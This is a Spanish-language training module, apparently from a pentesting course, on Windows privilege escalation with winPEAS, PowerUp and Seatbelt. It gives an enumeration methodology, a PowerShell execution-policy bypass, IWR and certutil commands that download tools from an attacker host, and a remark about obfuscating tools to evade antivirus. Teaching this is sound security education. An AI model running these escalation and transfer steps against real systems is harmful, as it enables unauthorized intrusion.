# 🤖 Automatización y metodología en Windows

<img src="../0-assets/04-winpeas.svg" alt="winPEAS" width="100%">

---

## 🎯 Objetivos de aprendizaje

- Usar winPEAS, PowerUp y Seatbelt
- Interpretar su salida
- Seguir una metodología completa
- Transferir herramientas al Windows objetivo

---

## 📚 Las herramientas

| Herramienta | Qué hace |
| --- | --- |
| **winPEAS** | Enumeración exhaustiva; resalta vectores |
| **PowerUp** (PowerShell) | Comprueba servicios, rutas, AlwaysInstallElevated |
| **Seatbelt** | Recolección de información de seguridad |
| **SharpUp** | Versión en C# de PowerUp |
| **accesschk** (Sysinternals) | Permisos de servicios y archivos |
| **wesng** | Exploits de parches faltantes desde systeminfo |

```powershell
# PowerUp
powershell -ep bypass
. .\PowerUp.ps1
Invoke-AllChecks
```

```cmd
winPEASx64.exe
```

---

## 🎨 Interpretar winPEAS

Como linpeas, winPEAS usa colores: **rojo** = muy probable, **amarillo** = revisar. Resalta:

- Servicios modificables y rutas sin comillas.
- Privilegios de token peligrosos (`SeImpersonate`).
- Credenciales guardadas.
- AlwaysInstallElevated.

Pero **confirma** cada hallazgo: winPEAS señala, tú explotas y entiendes.

---

## 🧭 Metodología Windows

```
1. ¿Quién soy?       whoami /all  (grupos + privilegios)
2. Sistema           systeminfo (versión, hotfix)
3. Privilegios       whoami /priv  → ¿SeImpersonate?
4. Servicios         rutas sin comillas, permisos (PowerUp)
5. Registro          AlwaysInstallElevated, autologon
6. Credenciales      cmdkey, Unattend.xml, historiales
7. Parches faltantes systeminfo → wesng (último recurso)
```

Un `whoami /priv` con `SeImpersonate` cambia toda la estrategia: ve directo al potato.

---

## 📦 Transferir herramientas

Windows no trae `curl`/`wget` clásicos siempre, pero sí PowerShell:

```powershell
# Descargar desde tu Kali (python3 -m http.server)
IWR -Uri http://192.168.56.1:8000/winPEASx64.exe -OutFile winPEAS.exe
# o
certutil -urlcache -f http://192.168.56.1:8000/winPEAS.exe winPEAS.exe
```

> 💡 Los antivirus detectan winPEAS/mimikatz. En laboratorio no importa; en un pentest real se usan versiones ofuscadas o técnicas manuales.

---

## 🔗 Cierre del bloque de escalada

```
16 Escalada en Linux    → root
17 Escalada en Windows  → SYSTEM
18-19 Active Directory  → de una máquina al dominio entero
```

Con una máquina Windows comprometida y credenciales en mano, el siguiente salto es el **dominio**.

---

## ✅ Comprueba que entendiste

1. ¿Qué comprueba PowerUp con `Invoke-AllChecks`?
2. ¿Por qué `whoami /priv` decide tu estrategia?
3. ¿Cómo transfieres una herramienta a un Windows sin wget?

[← Tokens y UAC](03-tokens-uac.md) · [Ejercicios →](../2-ejercicios/01-enumeracion-windows.md)